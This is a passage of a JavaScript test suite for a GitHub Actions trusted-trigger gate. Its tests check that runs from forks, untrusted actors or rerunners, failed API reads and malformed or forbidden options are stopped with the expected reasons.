    const run = (faultReason) => gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), prNumber: "42", github: routes(), faultReason });
    assert.deepEqual(await run("true"), STOPPED("read-fault"));
    assert.deepEqual(await run(undefined), STOPPED("no-pr"));
    assert.deepEqual(await run(""), STOPPED("no-pr"));
  });

  test(`fault-reason: ${label} on both reads of the run's pull requests stops with read-fault`, async () => {
    const github = fakeGitHub({ [commitPulls]: fault(), "POST /graphql": fault() });
    assert.deepEqual(await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github, faultReason: "true" }), STOPPED("read-fault"));
  });

  test(`fault-reason: ${label} on this run's own record stops with read-fault, and with the input off with untrusted-rerunner`, async () => {
    const run = (faultReason) => gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ownRun: fault(), faultReason });
    assert.deepEqual(await run("true"), STOPPED("read-fault"));
    assert.deepEqual(await run(undefined), STOPPED("untrusted-rerunner"));
  });
}

test("fault-reason: a read that got no answer stops with read-fault", async () => {
  const github = fakeGitHub({});
  const offline = async (method, apiPath) => {
    if (`${method} ${apiPath}` === pullRoute) {
      github.calls.push(`${method} ${apiPath}`);
      throw Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNRESET" } });
    }
    return github(method, apiPath);
  };
  offline.calls = github.calls;
  offline.routes = github.routes;
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), prNumber: "42", github: offline, faultReason: "true" }), STOPPED("read-fault"));
});

test("fault-reason: every refusal on an answer GitHub gave keeps its reason", async () => {
  const on = { faultReason: "true" };
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), prNumber: "42", ...on }), STOPPED("no-pr"));
  assert.deepEqual(await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ownRun: new GitHubError(403, "own run"), ...on }), STOPPED("untrusted-rerunner"));
  const fork = fixture("event-pull-request.json");
  fork.pull_request.head.repo.full_name = "stranger/claude-code-plugins";
  assert.deepEqual(await gate({ eventName: "pull_request", event: fork, ...on }), STOPPED("fork"));
  const actor = fixture("event-pull-request.json");
  actor.sender = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event: actor, ...on }), STOPPED("untrusted-actor"));
  const author = fixture("event-pull-request.json");
  author.pull_request.user = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event: author, ...on }), STOPPED("untrusted-author"));
  assert.deepEqual(await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), triggeringActor: "stranger", ...on }), STOPPED("untrusted-rerunner"));
  const run = fixture("event-workflow-run.json");
  run.workflow_run.triggering_actor = STRANGER;
  assert.deepEqual(await gate({ eventName: "workflow_run", event: run, github: fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] }), ...on }), STOPPED("untrusted-actor"));
  assert.deepEqual(await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github: fakeGitHub({ [commitPulls]: [] }), ...on }), STOPPED("no-pr"));
  assert.deepEqual(await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ...on }), PROCEED);
});

test("options-json: action.yml contracts to <= 7 inputs and forwards OPTIONS_JSON and OPTIONS_PAYLOAD_FILE", async () => {
  const action = readFileSync(path.join(HERE, "action.yml"), "utf8");
  const inputsSection = /\ninputs:\n([\s\S]*?)\noutputs:\n/.exec(action)?.[1] ?? "";
  const inputNames = [...inputsSection.matchAll(/^ {2}([a-z][a-z0-9-]*):$/gm)].map((m) => m[1]);
  assert.ok(inputNames.length <= 7, `expected <= 7 inputs, got ${inputNames.length}: ${inputNames.join(", ")}`);
  assert.ok(inputNames.includes("options-json"));
  assert.ok(inputNames.includes("payload-file"));
  assert.match(action, /\n {8}CHECK_TRUSTED_TRIGGER_STRICT_OPTIONS: "true"\n/);
  assert.match(action, /\n {8}OPTIONS_JSON: \$\{\{ inputs\.options-json \}\}\n/);
  assert.match(action, /\n {8}OPTIONS_PAYLOAD_FILE: \$\{\{ inputs\.payload-file \}\}\n/);

  const outputPath = writeJson("options-json-out", "");
  const eventPath = writeJson("options-json-event.json", fixture("event-pull-request.json"));
  const own = { id: Number(OWN_RUN_ID), run_attempt: 1, triggering_actor: USERS["kyle-sexton"] };
  await main({
    env: {
      EVENT_NAME: "pull_request",
      OPT_DEFAULT_EVENT_NAME: "pull_request",
      EVENT_PATH: eventPath,
      OPT_DEFAULT_EVENT_PATH: eventPath,
      TRIGGERING_ACTOR: "kyle-sexton",
      OPT_DEFAULT_TRIGGERING_ACTOR: "kyle-sexton",
      TRUSTED_ACTORS_PATH: LIST,
      REPOSITORY,
      GITHUB_OUTPUT: outputPath,
      GITHUB_RUN_ID: OWN_RUN_ID,
      GITHUB_RUN_ATTEMPT: "1",
      OPTIONS_JSON: JSON.stringify({ "fault-reason": true }),
    },
    github: fakeGitHub({ [OWN_ROUTE]: new GitHubError(503, "down") }),
    sleep: async () => {},
  });
  assert.deepEqual(readOutputs(readFileSync(outputPath, "utf8")), STOPPED("read-fault"));

  const unknownPayload = writeJson("unknown-payload.json", { "bogus-key": "x" });
  for (const [label, extraEnv] of [
    ["invalid options-json", { OPTIONS_JSON: "{bad" }],
    ["forbidden github-token", { OPTIONS_JSON: JSON.stringify({ "github-token": "ghp_x" }) }],
    ["unknown option in options-json", { OPTIONS_JSON: JSON.stringify({ "unknown-flag": true }) }],
    ["unknown option in payload-file", { OPTIONS_PAYLOAD_FILE: unknownPayload }],
    ["unreadable payload-file", { OPTIONS_PAYLOAD_FILE: path.join(dir, "missing.json") }],
  ]) {
    const failOut = writeJson(`fail-${label.replaceAll(" ", "-")}`, "");
    await main({
      env: {
        EVENT_NAME: "pull_request",
        EVENT_PATH: eventPath,
        TRUSTED_ACTORS_PATH: LIST,
        REPOSITORY,
        GITHUB_OUTPUT: failOut,
        GITHUB_RUN_ID: OWN_RUN_ID,
        GITHUB_RUN_ATTEMPT: "1",
        ...extraEnv,
      },
      github: fakeGitHub({ [OWN_ROUTE]: own }),
      sleep: async () => {},
    });
    assert.deepEqual(readOutputs(readFileSync(failOut, "utf8")), STOPPED("list-unreadable"), label);
  }
});

test("options-json: strict mode ignores ambient legacy env vars and rejects unknown keys", async () => {
  const standardsDir = path.join(dir, "standards");
  mkdirSync(path.join(standardsDir, "components/trusted-actors"), { recursive: true });
  writeFileSync(path.join(standardsDir, "components/trusted-actors/trusted-actors.json"), readFileSync(LIST, "utf8"));
  const dispatchEventPath = writeJson("strict-dispatch.json", fixture("event-workflow-dispatch.json"));
  const own = { id: Number(OWN_RUN_ID), run_attempt: 1, triggering_actor: USERS["kyle-sexton"] };
  const baseStrictEnv = {
    CHECK_TRUSTED_TRIGGER_STRICT_OPTIONS: "true",
    EVENT_NAME: "workflow_dispatch",
    OPT_DEFAULT_EVENT_NAME: "workflow_dispatch",
    EVENT_PATH: dispatchEventPath,
    OPT_DEFAULT_EVENT_PATH: dispatchEventPath,
    TRIGGERING_ACTOR: "kyle-sexton",
    OPT_DEFAULT_TRIGGERING_ACTOR: "kyle-sexton",
    STANDARDS_DIR: standardsDir,
    LANES_APP_ID: "",
    REPOSITORY,
    GITHUB_RUN_ID: OWN_RUN_ID,
    GITHUB_RUN_ATTEMPT: "1",
  };

  const defaultOut = writeJson("strict-default-out", "");
  const defaultGithub = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/999`]: fixture("api-pull-42.json"),
    [OWN_ROUTE]: own,
  });
  await main({
    env: {
      ...baseStrictEnv,
      GITHUB_OUTPUT: defaultOut,
      OPTIONS_JSON: "{}",
      REQUIRE_PR: "false",
      PR_NUMBER: "999",
    },
    github: defaultGithub,
    sleep: async () => {},
  });
  assert.deepEqual(readOutputs(readFileSync(defaultOut, "utf8")), STOPPED("no-pr"));
  assert.deepEqual(defaultGithub.calls, []);

  const overrideOut = writeJson("strict-override-out", "");
  const overrideGithub = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/42`]: fixture("api-pull-42.json"),
    [`GET /repos/${REPOSITORY}/pulls/999`]: { ...fixture("api-pull-42.json"), number: 999 },
    [OWN_ROUTE]: own,
  });
  await main({
    env: {
      ...baseStrictEnv,
      GITHUB_OUTPUT: overrideOut,
      OPTIONS_JSON: JSON.stringify({ "pr-number": "42" }),
      REQUIRE_PR: "false",
      PR_NUMBER: "999",
    },
    github: overrideGithub,
    sleep: async () => {},
  });
  assert.deepEqual(readOutputs(readFileSync(overrideOut, "utf8")), PROCEED);
  assert.ok(!overrideGithub.calls.includes(`GET /repos/${REPOSITORY}/pulls/999`));

  const unknownOut = writeJson("strict-unknown-out", "");
  const warnings = [];
  const origWrite = process.stderr.write.bind(process.stderr);
  process.stderr.write = (chunk) => {
    warnings.push(String(chunk));
    return true;
  };
  try {
    await main({
      env: {
        ...baseStrictEnv,
        GITHUB_OUTPUT: unknownOut,
        OPTIONS_JSON: JSON.stringify({ "not-a-real-option": "1" }),
      },
      github: fakeGitHub({ [OWN_ROUTE]: own }),
      sleep: async () => {},
    });
  } finally {
    process.stderr.write = origWrite;
  }
  assert.deepEqual(readOutputs(readFileSync(unknownOut, "utf8")), STOPPED("list-unreadable"));
  assert.ok(warnings.some((line) => line.includes("::warning::check-trusted-trigger:") && line.includes("not-a-real-option")));
});
